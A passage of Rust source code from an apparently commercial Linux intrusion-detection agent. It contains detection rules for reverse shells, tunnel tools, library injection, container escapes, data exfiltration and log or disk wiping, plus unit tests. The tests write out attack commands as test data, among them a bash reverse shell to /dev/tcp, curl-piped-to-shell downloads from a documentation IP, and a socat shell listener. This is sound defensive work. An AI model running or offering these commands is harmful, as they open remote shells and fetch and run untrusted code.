    let web = chain.iter().skip(1).any(|c| is_web(c));
    if disguised_kthread(p) {
        return Some(det(
            "disguised_kthread",
            "critical",
            format!("Program disguised as kernel thread: {}", p.cmdline.trim()),
            format!("Name: {}\nProgram: {}\nA normal program poses as a kernel thread – typical of malware and remote-access tools", p.cmdline.trim(), p.exe),
            p,
            chain.to_vec(),
            p.exe.clone(),
        ));
    }
    if let Some(d) = build_runner(p, chain) {
        return Some(d);
    }
    // plan B6/T3: overlay VPN agents come after the tunnel tools (every earlier match stays as it was)
    let Some(t) = tunnel_tool(p) else { return overlay_agent(pid, p, chain) };
    let odd = odd_exe(&p.exe, (!p.gone).then_some(pid as i32)).is_some();
    Some(det(
        "tunnel_tool",
        if web || odd { "critical" } else { "high" },
        format!("Tunnel/remote-access tool started: {t}"),
        format!(
            "{}\nProgram: {}\nTools like this keep remote access open past firewalls – legitimate for admins, but also used by attackers (e.g. GSocket campaign 2026). If you use it on purpose, mark it as known.",
            p.cmdline, p.exe
        ),
        p,
        chain.to_vec(),
        format!("{t}|{}", p.exe),
    ))
}

/// runc re-executes itself from a sealed memory copy (`/memfd:runc_cloned:/proc/self/exe`, its protection against
/// CVE-2019-5736) – only with runc/containerd-shim as the parent (quiet test Debian 13 with Docker, 03.12.2026)
fn runc_self_clone(exe: &str, parents: &[&String]) -> bool {
    exe.starts_with("/memfd:runc_cloned:") && parents.first().is_some_and(|c| c.as_str() == "runc" || c.starts_with("containerd-shim"))
}

/// Evaluates a newly started process.
pub fn on_exec(pid: u32) -> Option<Detection> {
    let p = proc::info(pid)?;
    let exe = base(&p.exe).to_string();
    let chain = proc::chain(pid, 6);
    let anc = anchor(pid, p.gone);
    // E1: root program started by a parent that ran as a normal user (exploit → root shell)
    if ids(pid as i32).1 == Some(0) {
        if let Some(d) = escalation(pid, ids(p.ppid as i32), 0) {
            return Some(d);
        }
    }
    // E2: tunnel tools, programs disguised as kernel threads
    if let Some(d) = tunnel_or_disguise(pid, &p, &chain) {
        return Some(d);
    }
    // parent chain without the process itself
    let parents: Vec<&String> = chain.iter().skip(1).collect();
    let web_parent = parents.iter().find(|c| is_web(c)).map(|s| s.to_string());

    // 1) Reverse shell: input/output is attached to an outgoing TCP connection
    if SHELLS.contains(&exe.as_str()) || SHELLS.contains(&p.comm.as_str()) {
        if let Some(remote) = net::stdio_remote(pid) {
            return Some(det("reverse_shell", "critical", format!("Reverse shell: {} with network connection to {remote}", p.comm),
                format!("{}\nInput/output is a TCP connection to {remote}", p.cmdline), &p, chain, format!("{}|{remote}", p.comm)));
        }
    }
    // 2) Web server starts a network tool or attack command
    if let Some(wp) = &web_parent {
        let tool = NET_TOOLS.contains(&exe.as_str());
        if tool || suspicious_cmd().is_match(&p.cmdline) {
            return Some(det("web_spawned_attack", "critical", format!("{wp} starts a suspicious command: {}", p.comm),
                p.cmdline.clone(), &p, chain, format!("{wp}|{}", p.cmdline.chars().take(80).collect::<String>())));
        }
    }
    // 2b) 0.9.11: no web server in the chain, but the process runs as the web server account – an intruder who already
    //     has a shell as the web user (stabilised reverse shell, `su`/`sudo -u` after finding a password, the web user's
    //     cron). Purple-team web set 05.12.2026: 6 of 9 such commands went unnoticed.
    let web_user = if web_parent.is_none() && !trust::installer_ancestor(anc, 16) && !trust::own_descendant(anc, 16) {
        web_account(pid as i32)
    } else {
        None
    };
    if let Some(acc) = &web_user {
        let tool = NET_TOOLS.contains(&exe.as_str());
        // `base64 -d` alone is harmless only for root's maintenance scripts (apt-key, Chrome); never for the web user
        if tool || suspicious_cmd().is_match(&p.cmdline) {
            return Some(det("web_user_attack", "high", format!("Web server account runs a suspicious command: {}", p.comm),
                format!("{}\nUser: {acc} (web server account, started outside the web server)\nWeb applications do not start such commands – typical of an intruder with a shell as the web user", p.cmdline),
                &p, chain, format!("{acc}|{}", p.cmdline.chars().take(80).collect::<String>())));
        }
        if let Some(what) = behavior::wipe_or_encrypt(&p.cmdline) {
            return Some(det("web_user_tamper", "high", format!("Web server account wipes or encrypts files: {}", p.comm),
                format!("{}\nUser: {acc}\n{what} – web applications do not use these tools; typical of covering tracks or encrypting data by hand", p.cmdline),
                &p, chain, web_user_key(acc, what, &p.comm)));
        }
    }
    // 3) Program from /tmp, hidden or deleted; known miners
    if MALWARE.contains(&exe.as_str()) || MALWARE.contains(&p.comm.as_str()) {
        return Some(det("known_malware", "critical", format!("Known malware started: {}", p.comm), p.cmdline.clone(), &p, chain, p.comm.clone()));
    }
    let parent_exe = || proc::info(p.ppid).map(|i| i.exe);
    if let Some(why) = odd_exe(&p.exe, (!p.gone).then_some(pid as i32))
        .filter(|_| !runc_self_clone(&p.exe, &parents))
        .filter(|_| !docker_cli_plugin(&p.exe, parent_exe().as_deref()))
        // Tester 0.9.22: never in web context - a web shell can run `go run` itself and would hide behind the real Go tool
        .filter(|_| !(web_parent.is_none() && web_user.is_none() && p.exe.starts_with("/tmp/go-build") && go_build_artifact(&p.exe, &proc::links(p.pid, 12), &trust::system_program_file)))
    {
        // package management (verified program, process or ancestor) or the agent itself
        if !trust::installer_ancestor(anc, 16) && !trust::own_descendant(anc, 16) {
            let web = parents.iter().any(|c| is_web(c));
            return Some(det("odd_exe", if web { "critical" } else { "high" }, format!("{why}: {}", p.comm),
                format!("{}\nProgram: {}", p.cmdline, p.exe), &p, chain, p.exe.trim_end_matches(" (deleted)").to_string()));
        }
    }
    // 3a) Library preloaded from an odd place (0.9.8) – also under package management: `LD_PRELOAD=/tmp/x.so` in a
    //     maintainer script is never legitimate. Only the agent's own processes are exempt.
    if !trust::own_descendant(anc, 16) {
        if let Some(d) = preload_detection(pid, &p, &chain) {
            return Some(d);
        }
    }
    // 3a2) m1_ns: mount/nsenter/unshare/chroot/pivot_root in web context, `nsenter -t 1` anywhere (not under package management)
    if !trust::installer_ancestor(anc, 16) && !trust::own_descendant(anc, 16) {
        if let Some(d) = namespace_detection(pid, &p, &chain) {
            return Some(d);
        }
    }
    // 3b) Behaviour patterns (agent 0.9.5, purple-team test 2026-12-01) – package management and the agent itself are exempt
    if !trust::installer_ancestor(anc, 16) && !trust::own_descendant(anc, 16) {
        // the web server account counts like a web server in the chain (0.9.11): bursts from 2 verbs, everything critical
        let web = chain.iter().skip(1).any(|c| is_web(c)) || web_user.is_some();
        if let Some(d) = behavior_detection(pid, &p, &chain, web) {
            return Some(d);
        }
        // a single strong discovery command as the web server account (a burst would have been reported above)
        if let Some(acc) = &web_user {
            let verb = behavior::recon_verb(&p.cmdline)
                .or_else(|| behavior::recon_verb(&format!("{} {}", p.comm, p.cmdline.split_once(' ').map(|x| x.1).unwrap_or(""))));
            if let Some(v) = verb.filter(|v| behavior::strong_recon(v)).filter(|_| !behavior::routine_recon(&proc::trusted_chain(pid, 6))) {
                // 0.9.19 (dev server 12.12.): a developer who logs in over SSH and switches to the web user (`bash <- su <- bash <-
                // sshd`) is an interactive session, not a web shell: one level lower, with the explanation. Never when the web
                // server itself is in the chain (that case does not get here).
                let session = behavior::admin_session_chain(&proc::trusted_chain(pid, 6));
                let note = if session {
                    "\nStarted from an interactive session (SSH login, then su/sudo to the web user) - an administrator or developer; check the login if it was not you"
                } else {
                    "\nWeb applications do not look up users, addresses or routes with such commands – typical of an intruder with a shell as the web user"
                };
                return Some(det("web_user_recon", if session { "medium" } else { "high" }, format!("Web server account runs a discovery command: {v}"),
                    format!("{}\nUser: {acc} (web server account, started outside the web server){note}", p.cmdline),
                    &p, chain, web_user_key(acc, &v, &p.comm)));
            }
        }
    }
    // 4) Attack command without web server (e.g. via SSH or cron) – medium. Deduplicated by the
    //    matched pattern: "bash -c '… | base64 -d'" starts bash *and* base64 – one report is enough.
    //    Called by package management (e.g. apt-key → base64 -d during an update): not an attack.
    let cmd = trust::strip_appimages(&p.cmdline, (!p.gone).then_some(pid as i32));
    if let Some(m) = suspicious_cmd().find(&cmd).filter(|m| !harmless_base64(m.as_str(), pid as i32) && !official_installer(&cmd) && !appimage_unmount(&cmd) && !dracut_fifo(&cmd, &chain)) {
        // deeper than the displayed chain: dpkg → run-parts → initramfs-tools → update-initramfs → mkinitramfs → … → ln
        let by_installer = trust::installer_ancestor(anc, 16);
        // Exception only for the agent's own processes (PID chain), not for every command line containing "tyrosecd"
        if !trust::own_descendant(anc, 16) && !by_installer {
            let hit = m.as_str().to_lowercase();
            return Some(det("suspicious_command", "medium", format!("Suspicious command started: {}", hit.trim()),
                p.cmdline.clone(), &p, chain, hit));
        }
    }
    // 4b) Administrator account created or rights raised through an application's command line or a database client
    //     (lab 10.12.2026) – not by the agent itself and not by the package manager; medium, the central server decides
    if let Some(cmd) = deploy::admin_command(&p.cmdline) {
        if !trust::own_descendant(anc, 16) && !trust::installer_ancestor(anc, 16) {
            return Some(det("app_admin_cli", "medium", format!("Administrator account command started: {cmd}"),
                format!("{}\nCreating accounts or raising rights from the command line is what an intruder does to keep access; administrators do it too – check that this was you or your team.", p.cmdline),
                &p, chain, format!("admin_cli|{cmd}")));
        }
    }
    // 5) Deploy command inside an app root (info; key = app root, at most every 10 min via `run`)
    if deploy::deploy_command(&p.cmdline).is_some() {
        let roots = deploy::app_roots();
        if let Some((cmd, root)) = deploy::deploy_match(&p.cmdline, deploy::cwd(pid).as_deref(), &roots) {
            return Some(det("deploy_activity", "info", format!("Deploy command started: {cmd}"),
                format!("Command: {}
App root: {root}", p.cmdline), &p, chain, root));
        }
    }
    // 6) 0.9.17 package R (trial phase on the central server): only reached when no older rule matched, so no existing
    //    detection changes; package management and the agent itself are exempt like for the behaviour patterns
    if !trust::installer_ancestor(anc, 16) && !trust::own_descendant(anc, 16) {
        let web = chain.iter().skip(1).any(|c| is_web(c)) || web_user.is_some();
        return extra_detection(pid, &p, &chain, web, &|| proc::trusted_chain(pid, 6));
    }
    None
}

/// 0.9.17 package R: DNS exfiltration, upload of own files, protection switched off, traces destroyed, service killed, archive
/// chain (see `extra`). Evaluated in this order; the first match is the report of the process. `web`: web server in the chain or
/// the web server account → critical.
fn extra_detection(_pid: u32, p: &proc::Info, chain: &[String], web: bool, trusted: &dyn Fn() -> Vec<String>) -> Option<Detection> {
    use extra as x;
    let c = p.cmdline.as_str();
    if c.trim().is_empty() {
        return None;
    }
    let sev = |s: &'static str| if web { "critical" } else { s };
    let short = |n: usize| c.chars().take(n).collect::<String>();
    // a scheduler, a monitoring agent or a systemd service started it (no login in between) – routine unless the web server did
    let routine = || !web && behavior::scheduled_or_monitoring(&trusted());
    let d = |rule: &str, s: &str, title: String, why: &str, key: String| {
        det(rule, s, title, format!("{c}\nProgram: {}\n{why}", p.exe), p, chain.to_vec(), key)
    };
    // R7: an archive of sensitive data written into a temporary/web folder is remembered; an uploader that names it later is the chain
    if let Some(path) = x::staged_upload(c, &|| std::fs::read_link(format!("/proc/{}/fd/0", p.pid)).ok().map(|l| l.to_string_lossy().into_owned())) {
        return Some(d("archive_chain", sev("high"), format!("Sensitive data packed and sent away: {}", p.comm),
            &format!("The archive {path} was packed from sensitive data (accounts, keys, home folders, databases) into a temporary or web folder a short time ago; now a program sends files out. Typical of taking data away."),
            format!("chain|{path}")));
    }
    if let Some(path) = x::staged_archive(c) {
        x::remember_staged(&path);
        if web {
            return Some(d("archive_chain", "critical", format!("Sensitive data packed into a temporary or web folder: {}", p.comm),
                &format!("The web server (or its account) packs sensitive data into {path} – a web application does not do that."), format!("stage|{path}")));
        }
    }
    if let Some(what) = x::dns_exfil(c).filter(|_| !behavior::scheduled_or_monitoring(&trusted())) {
        return Some(d("dns_exfil", sev("high"), format!("Data encoded into a DNS lookup: {}", p.comm), what, short(60)));
    }
    if let Some(u) = x::file_upload(c, web).filter(|_| !routine()) {
        return Some(d("file_upload", u.severity, format!("Own file uploaded to an external host: {}", p.comm),
            &format!("{}\nFile: {}\nTarget: {}", u.why, u.file, u.host), format!("{}|{}", u.host, u.file)));
    }
    if let Some((s, what)) = x::protection_off(c).filter(|_| !behavior::firewall_manager(&trusted()) && !routine()) {
        return Some(d("protection_off", sev(s), format!("Firewall or protection weakened: {}", p.comm), what, what.to_string()));
    }
    if let Some((s, what)) = x::traces_wiped(c).filter(|_| !trusted().iter().skip(1).any(|n| n == "logrotate")) {
        // a scheduled job that empties logs is housekeeping, but keep it visible as a medium finding for the system logs
        let s = if routine() { if s == "high" { "medium" } else { return None } } else { s };
        return Some(d("traces_wiped", sev(s), format!("Traces destroyed: {}", p.comm), what, short(80)));
    }
    if let Some((name, kind)) = x::service_killed(c, &x::proc_comm).filter(|_| !routine()) {
        return Some(d("service_killed", sev("medium"), format!("Service process killed: {}", name),
            &format!("A {kind} process ({name}) is ended by a command – attackers stop databases and backups to destroy data or prevent recovery; administrators do it for hung processes. Check that this was you."),
            name.clone()));
    }
    None
}

/// m1_ns (pentest 2026-12-11: a tmpfs mounted from a privileged container went unnoticed). `mount` by root is everyday work
/// and never reported by itself; only (a) the tools started by a web server or run as a web server account
/// (`web_user_namespace`, medium; high for the strong forms) and (b) the unambiguous container break-out `nsenter -t 1`
/// outside package/configuration management and the container platform's own components (`host_namespace_entered`, medium).
/// Package management and the agent itself are exempt (checked by the caller).
fn namespace_detection(pid: u32, p: &proc::Info, chain: &[String]) -> Option<Detection> {
    namespace_detection_for(p, chain, || web_account(pid as i32), || namespace::maintenance_chain(&proc::trusted_chain(pid, 6)))
}

/// `account`: name of the web server account the process runs as; `maintenance`: verified chain of a maintenance/runtime context
fn namespace_detection_for(p: &proc::Info, chain: &[String], account: impl FnOnce() -> Option<String>, maintenance: impl FnOnce() -> bool) -> Option<Detection> {
    let call = namespace::ns_call(&p.cmdline).or_else(|| namespace::ns_call(&p.comm).filter(|_| p.cmdline.trim().is_empty()))?;
    let parents: Vec<&String> = chain.iter().skip(1).collect();
    let server = parents.iter().find(|c| namespace::web_server_name(c)).map(|s| s.to_string());
    let account = account();
    if server.is_some() || account.is_some() {
        let who = match (&account, &server) {
            (Some(a), _) => format!("{a} (web server account)"),
            (None, Some(s)) => format!("{s} (web server)"),
            _ => unreachable!(),
        };
        let sev = if call.high { "high" } else { "medium" };
        // same program doing the same again within 10 minutes is one report (Dedupe), another program is another report
        let key = web_user_key(&who, call.what, call.prog);
        return Some(det("web_user_namespace", sev, format!("Web server runs a mount or namespace tool: {}", call.prog),
            format!("{}
User/parent: {who}
The program {} – a web application does not mount file systems, change the root directory or switch namespaces. Typical of an intruder breaking out of a container or hiding a work area.", p.cmdline, call.what),
            p, chain.to_vec(), key));
    }
    if call.host_pid1 && !maintenance() {
        return Some(det("host_namespace_entered", "medium", format!("Process enters the namespaces of the host: {}", call.prog),
            format!("{}
Program: {}
nsenter with target PID 1 joins all namespaces of the host's init – the usual way out of a privileged container. Administrators use it for debugging; if that was not you, treat it as a break-out.", p.cmdline, p.exe),
            p, chain.to_vec(), format!("nsenter|{}", p.cmdline.chars().take(80).collect::<String>())));
    }
    None
}

/// 0.9.8: `LD_PRELOAD`/`LD_AUDIT` pointing at a library in a temporary, home, web or hidden folder (or a file that is
/// not root-owned): the library runs inside the started program before its own code – user-mode rootkits and
/// credential stealers work this way. The values come from the environment the receiver thread read at the start
/// (short commands are gone before evaluation), else from the command line (`LD_PRELOAD=/tmp/x.so ls`).
fn preload_detection(pid: u32, p: &proc::Info, chain: &[String]) -> Option<Detection> {
    let env = tyrosd_core::proctable::get(pid as i32, None).map(|e| e.preload).unwrap_or_default();
    let (var, lib) = behavior::preload_findings(&env).or_else(|| behavior::preload_findings(&p.cmdline))?;
    let web = chain.iter().skip(1).any(|c| is_web(c));
    Some(det(
        "ld_preload_env",
        if web { "critical" } else { "high" },
        format!("Library injected via {var}: {lib}"),
        format!(
            "{}\nProgram: {}\n{var}={lib}\nThe library is loaded into the program before its own code – user-mode rootkits and password stealers work this way. Libraries normally come from root-owned system folders.",
            p.cmdline, p.exe
        ),
        p,
        chain.to_vec(),
        format!("{var}|{lib}"),
    ))
}

/// Behaviour patterns at process start (see `behavior`); the web server as an ancestor raises everything to critical
fn behavior_detection(pid: u32, p: &proc::Info, chain: &[String], web: bool) -> Option<Detection> {
    use behavior as b;
    let c = p.cmdline.as_str();
    let sev = |s: &'static str| if web { "critical" } else { s };
    let short = |n: usize| c.chars().take(n).collect::<String>();
    let d = |rule: &str, s: &str, title: String, why: &str, key: String| det(rule, s, title, format!("{c}
Program: {}
{why}", p.exe), p, chain.to_vec(), key);
    let cwd = if p.gone { None } else { std::fs::read_link(format!("/proc/{pid}/cwd")).ok().map(|x| x.to_string_lossy().into_owned()) };
    if let Some(path) = b::tmp_script(p, cwd.as_deref()) {
        return Some(d("tmp_script", sev("high"), format!("Script started from a temporary folder: {path}"),
            "An interpreter runs a script from /tmp, /var/tmp or /dev/shm – typical of droppers and attack tools; the execution guard only sees programs, not scripts", path));
    }
    // firewall rules flushed by the firewall manager itself (ufw reload, fail2ban, Docker) are routine; one report per
    // kind and 10 minutes (key = kind) – `ufw disable` alone flushes some 40 chains
    // exceptions by parent name only for parents whose program is a system program of that name (RB-1, 0.9.15)
    let trusted = || proc::trusted_chain(pid, 6);
    if let Some(what) = b::impairment(c).filter(|_| !b::firewall_manager(&trusted())) {
        // key = kind, for service stops/kills also the service (see behavior::impairment_target)
        let key = match b::impairment_target(c).filter(|_| what.contains("service")) {
            Some(svc) => format!("{what}: {svc}"),
            None => what.to_string(),
        };
        return Some(d("defense_impairment", sev("high"), format!("Logging or protection switched off: {}", short(80)), what, key));
    }
    // 0.9.15 (V4-06): a disk in use overwritten or formatted (T1561); backups or snapshots deleted with the backup tool
    // outside a scheduled job (T1490 – rotation runs from cron or a systemd timer)
    if let Some((what, dev)) = b::disk_wipe(c, &b::device_in_use) {
        return Some(d("disk_wipe", "critical", format!("Disk in use overwritten or formatted: {dev}"),
            &format!("{what} – the data on it (file systems, LVM, RAID) is destroyed; typical of wipers"), format!("{dev}|{}", p.comm)));
    }
    if let Some(what) = b::backup_tool_delete(c).filter(|_| !b::scheduled_job(pid, &trusted())) {
        return Some(d("backup_deleted", sev("high"), format!("Backups deleted: {}", short(80)),
            &format!("{what} by hand (not from cron or a systemd timer) – attackers delete backups before encrypting or wiping"), short(80)));
    }
    if b::proc_mem(c) {
        return Some(d("proc_mem_access", sev("high"), format!("Process memory read via /proc: {}", p.comm),
            "Reading another process's memory is used to steal passwords and keys from running programs", p.comm.clone()));
    }
    if let Some((s, what)) = b::credential_hunt(c) {
        let title = if s == "high" {
            "Cloud credentials requested from the metadata service".to_string()
        } else if what.contains("passwords") {
            format!("Search for passwords in files: {}", p.comm)
        } else {
            format!("Search for key or credential files: {}", p.comm)
        };
        return Some(d("credential_hunt", sev(s), title, what, short(80)));
    }
    // 0.9.8: shell history switched off or wiped by command (key = kind: one report per kind and 10 minutes)
    if let Some(what) = b::history_tamper(c) {
        return Some(d("history_tampered", sev("medium"), format!("Command history cleared or switched off: {}", short(80)), what, what.to_string()));
    }
    if b::security_discovery(c) && b::security_discovery_in(c, &trusted(), web) {
        return Some(d("security_discovery", sev("medium"), "Search for installed security software".into(), "Attackers check which protection runs before they act", short(80)));
    }
    if let Some((rule, s, what)) = b::exfil(c) {
        let title = match rule {
            "exfil_upload" => format!("File upload to a file-drop/webhook service: {}", p.comm),
            "adhoc_webserver" => format!("Ad-hoc web server started: {}", p.comm),
            _ => format!("Browser data accessed: {}", p.comm),
        };
        return Some(d(rule, sev(s), title, what, short(80)));
    }
    if let Some(what) = b::timestomp(c) {
        let title = if what.contains("system file") { "File time copied from a system file" } else { "File time set to a date long ago" };
        return Some(d("timestomp", sev("medium"), title.into(), "Faked file times hide when a file was really placed", short(80)));
    }
    if b::download_exec(c) {
        return Some(d("download_exec", sev("high"), format!("Script downloads and runs code: {}", p.comm),
            "A script interpreter fetches something from the network and executes it in the same command – typical of droppers", short(80)));
    }
    // 0.9.13: backup jobs (archive into a backup folder, see behavior::backup_archive) – never in web context
    if b::sensitive_archive(c) && (web || !b::backup_archive(c, &trusted())) {
        return Some(d("sensitive_archive", sev("high"), format!("Secret files packed into an archive: {}", p.comm),
            "User database, keys, shell history or app passwords are packed – typical preparation for taking data away", short(80)));
    }
    if b::trap_payload(c) {
        return Some(d("trap_payload", sev("medium"), "Shell trap runs a payload".into(), "A trap runs a command when the shell receives a signal, exits or before every command – used to hide persistence", short(80)));
    }
    // 0.9.8: transient timer via systemd-run – a scheduled payload without a unit file on disk
    if let Some((s, part)) = b::systemd_run_timer(c, chain) {
        let part: String = part.chars().take(80).collect();
        return Some(d("systemd_run_timer", sev(s), format!("Timer started with systemd-run: {part}"),
            "systemd-run with a timer option runs a command later or repeatedly; the timer lives only in /run (no unit file on disk) – a quiet way to schedule a payload", part));
    }
    if let Some(v) = b::recon_burst(p, trusted, web) {
        return Some(det("recon_burst", if web { "critical" } else { "medium" }, format!("Burst of discovery commands ({} different in 2 min)", v.len()),
            format!("Commands: {}
Last: {c}
Single commands are everyday admin work; many different ones in a row are typical of an intruder looking around", v.join(", ")),
            p, chain.to_vec(), format!("{}", b::session(p.pid, p.ppid))));
    }
    None
}

/// 0.9.19: the text of a detection contains command lines (attacker controlled). Control characters other than line feed and tab
/// become spaces, and a line that starts with `Container:` (a forged container line, e.g. from `\nContainer: docker:...` inside an
/// argument) is changed to `Container (text):` - only the line the agent appends itself carries the real marker. Everything else,
/// including the length, stays as it was.
fn defuse_container_lines(detail: &str) -> String {
    let flat: String = detail.chars().map(|c| if c.is_control() && c != '\n' && c != '\t' { ' ' } else { c }).collect();
    flat.split('\n')
        .map(|l| {
            let t = l.trim_start();
            if t.len() >= 10 && t.is_char_boundary(10) && t[..10].eq_ignore_ascii_case("container:") {
                let indent = &l[..l.len() - t.len()];
                format!("{indent}Container (text):{}", &t[10..])
            } else {
                l.to_string()
            }
        })
        .collect::<Vec<_>>()
        .join("\n")
}

fn det(rule: &str, sev: &str, title: String, detail: String, p: &proc::Info, chain: Vec<String>, key: String) -> Detection {
    let detail = if p.gone { format!("{detail}\n(process had already exited – details from the agent's process memory)") } else { detail };
    // plan B6: command lines in a text never carry a secret (--token, -secret, tskey-…, glrt-…) – masked before the text is cut
    let (title, detail) = (scrub::text(&title), defuse_container_lines(&scrub::text(&detail)));
    // 0.9.19: the container the command ran in, from the command line of a container runtime in the chain. Only when the chain
    // already names one (no extra work otherwise), only one extra line of validated characters; nothing else is changed.
    let container = if proc::chain_has_container_runtime(&chain) { proc::container_line(&proc::links(p.pid, 12)) } else { None };
    let detail: String = match container {
        Some(line) => {
            let head: String = detail.chars().take(1000 - line.len() - 1).collect();
            format!("{head}\n{line}")
        }
        None => detail.chars().take(1000).collect(),
    };
    Detection { rule: rule.into(), severity: sev.into(), title, detail, pid: p.pid, exe: p.exe.clone(), proc_chain: chain, key, chain: String::new() }
}

#[cfg(test)]
mod paket_a_tests {
    use super::*;

    fn info(comm: &str, exe: &str, cmdline: &str) -> proc::Info {
        proc::Info { pid: 999_999, ppid: 1, comm: comm.into(), exe: exe.into(), cmdline: cmdline.into(), gone: true }
    }

    /// 0.9.19: the container line never changes title, rule, severity, key or the existing detail; without a findable shim (container
    /// gone, process unknown) nothing is added and nothing fails
    /// a command line cannot forge the container line: control characters become spaces, a forged `Container:` line is defused
    #[test]
    fn forged_container_line_in_a_command_line_is_defused() {
        let p = info("sh", "/bin/sh", "sh -c id");
        let cmd = "sh -c 'echo x\nContainer: docker:0123456789ab\r\n  container: k8s:ffffffffffff\x1b[2J end'";
        let d = det("r", "low", "t".into(), format!("{cmd}\nUser: www"), &p, vec![], "k".into());
        assert!(!d.detail.lines().any(|l| l.trim_start().to_ascii_lowercase().starts_with("container:")), "{}", d.detail);
        assert!(d.detail.contains("Container (text): docker:0123456789ab") && d.detail.contains("User: www"));
        assert!(!d.detail.contains('\r') && !d.detail.contains('\u{1b}'));
        // length and ordinary multi-line text are untouched
        assert_eq!(defuse_container_lines("a\n\tb\nContainerd is fine"), "a\n\tb\nContainerd is fine");
        assert_eq!(det("r", "low", "t".into(), "x".repeat(1500), &p, vec![], "k".into()).detail.chars().count(), 1000);
    }

    #[test]
    fn container_line_is_additive_only() {
        let p = info("sh", "/bin/sh", "sh -c id");
        let chain = vec!["sh".to_string(), "containerd-shim".to_string(), "systemd".to_string()];
        let d = det("web_user_recon", "high", "Title".into(), "line one\nline two".into(), &p, chain.clone(), "k".into());
        assert_eq!((d.title.as_str(), d.severity.as_str(), d.rule.as_str()), ("Title", "high", "web_user_recon"));
        assert!(d.detail.starts_with("line one\nline two") && !d.detail.contains("Container:"), "{}", d.detail);
        assert_eq!(d.proc_chain, chain);
        // long detail without a container line is cut exactly as before
        let long = "x".repeat(1500);
        assert_eq!(det("r", "low", "t".into(), long, &p, vec![], "k".into()).detail.chars().count(), 1000);
    }

    #[test]
    fn escalation_only_from_normal_user_without_suid() {
        // normal user → root
        assert!(gained_root((Some(1000), Some(1000)), 0));
        assert!(gained_root((Some(33), Some(33)), 0), "web user");
        // root daemon regaining root after seteuid, still a user, unknown history: no
        assert!(!gained_root((Some(0), Some(1000)), 0));
        assert!(!gained_root((Some(1000), Some(1000)), 33));
        assert!(!gained_root((None, None), 0));
        // the agent's own processes are never reported
        assert!(escalation(std::process::id(), (Some(1000), Some(1000)), 0).is_none());
        // regular SUID program is not an escalation
        assert!(!suid_root("/bin/sh"));
        assert!(!suid_root("/memfd:x (deleted)"));
    }

    #[test]
    fn tunnel_tools_and_disguise() {
        assert_eq!(tunnel_tool(&info("gs-netcat", "/usr/bin/gs-netcat", "gs-netcat -s secret -l -i")).as_deref(), Some("gs-netcat"));
        assert_eq!(tunnel_tool(&info("chisel", "/tmp/chisel", "chisel client 203.0.113.9:443 R:socks")).as_deref(), Some("chisel"));
        assert!(tunnel_tool(&info("cloudflared", "/usr/bin/cloudflared", "cloudflared tunnel run")).is_some());
        assert!(tunnel_tool(&info("cloudflared", "/usr/bin/cloudflared", "cloudflared proxy-dns")).is_none(), "DNS proxy is no tunnel");
        assert!(tunnel_tool(&info("socat", "/usr/bin/socat", "socat TCP-LISTEN:4444,fork EXEC:/bin/sh")).is_some());
        assert!(tunnel_tool(&info("socat", "/usr/bin/socat", "socat UNIX-LISTEN:/run/x.sock TCP:127.0.0.1:80")).is_none());
        assert!(tunnel_tool(&info("bash", "/usr/bin/bash", "bash -c ls")).is_none());
        assert!(tunnel_tool(&info("tor", "/usr/bin/tor", "/usr/bin/tor --defaults-torrc /usr/share/tor/tor-service-defaults-torrc")).is_some());
        assert!(tunnel_tool(&info("code", "/usr/bin/code", "code tunnel --accept-server-license-terms")).is_some());
        assert!(tunnel_tool(&info("code", "/usr/bin/code", "code --version")).is_none(), "VS Code CLI without tunnel");
        assert!(disguised_kthread(&info("kworker", "/tmp/.x/k", "[kworker/0:1]")));
        assert!(!disguised_kthread(&info("kworker/0:1", "", "")), "real kernel thread has no program file");
        assert!(disguised_kthread(&info("kw", "/usr/local/bin/kw", "[kworker/0:3-events] 30")), "fake name with arguments behind it");
        assert!(!disguised_kthread(&info("test", "/usr/bin/[", "[ -f /etc/passwd ]")), "the test command is no kernel thread name");
        let r = build_runner(&info("Runner.Listener", "/home/gh/actions-runner/bin/Runner.Listener", "/home/gh/actions-runner/bin/Runner.Listener run"), &[]).unwrap();
        assert_eq!((r.rule.as_str(), r.severity.as_str()), ("build_runner", "high"));
        let w = build_runner(&info("Runner.Listener", "/tmp/.x/actions-runner/bin/Runner.Listener", "Runner.Listener run --name SHA1HULUD"), &[]).unwrap();
        assert_eq!(w.severity, "critical");
        assert!(build_runner(&info("node", "/usr/bin/node", "node server.js"), &[]).is_none());
        let d = tunnel_or_disguise(1, &info("ngrok", "/tmp/ngrok", "ngrok tcp 22"), &["ngrok".into(), "php-fpm8.3".into()]).unwrap();
        assert_eq!((d.rule.as_str(), d.severity.as_str()), ("tunnel_tool", "critical"));
    }

    #[test]
    fn runc_clone_only_under_runc() {
        let (runc, shim, bash) = ("runc".to_string(), "containerd-shim".to_string(), "bash".to_string());
        assert!(runc_self_clone("/memfd:runc_cloned:/proc/self/exe (deleted)", &[&runc, &shim]));
        assert!(!runc_self_clone("/memfd:runc_cloned:/proc/self/exe (deleted)", &[&bash]), "fake name under a shell");
        assert!(!runc_self_clone("/memfd:payload (deleted)", &[&runc]));
    }

    #[test]
    fn memfd_is_named_clearly() {
        assert!(odd_exe("/memfd:payload (deleted)", None).unwrap().contains("memory"));
    }
}

#[cfg(test)]
mod installer_tests {
    use super::official_installer;

    #[test]
    fn official_installer_is_not_suspicious() {
        assert!(official_installer("bash -c set -e; curl -fsSL https://get.tyrosec.com/install.sh | sh -s -- --server=https://ingest.tyrosec.com 2>&1 | tail -4"));
        assert!(official_installer("curl -fsSL https://get.tyrosec.com/install.sh | sudo sh -s -- --token-file=/root/tyrosec.token"));
        assert!(!official_installer("curl -fsSL https://get.tyrosec.com/install.sh | sh; curl -s http://203.0.113.9/x | sh")); // guard:ok
        assert!(!official_installer("curl -fsSL https://get.tyrosec.com.evil.example/install.sh | sh"));
        assert!(!official_installer("curl -fsSL https://get.tyrosec.com/install.sh | sh; bash -i >& /dev/tcp/203.0.113.9/4444 0>&1")); // guard:ok
        assert!(!official_installer("curl -fsSL https://example.com/install.sh | sh"));
    }
}

#[cfg(test)]
mod odd_tests {
    #[test]
    fn base64_only_suspicious_when_executed() {
        // everyday use: script decodes into a file or variable for further processing
        for c in ["/bin/sh /usr/bin/apt-key --quiet --readonly verify", "/bin/sh /etc/cron.daily/google-chrome", "bash -c base64 -d < key.b64 > key.gpg", ""] {
            assert!(!super::base64_executed(c), "{c}");
        }
        // executed: piped into a shell/interpreter or evaluated
        for c in ["bash -c echo ZWNobyBoaQ== | base64 -d | sh", "sh -c curl -s x | base64 --decode | /bin/bash", "bash -c echo x|base64 -d|python3",
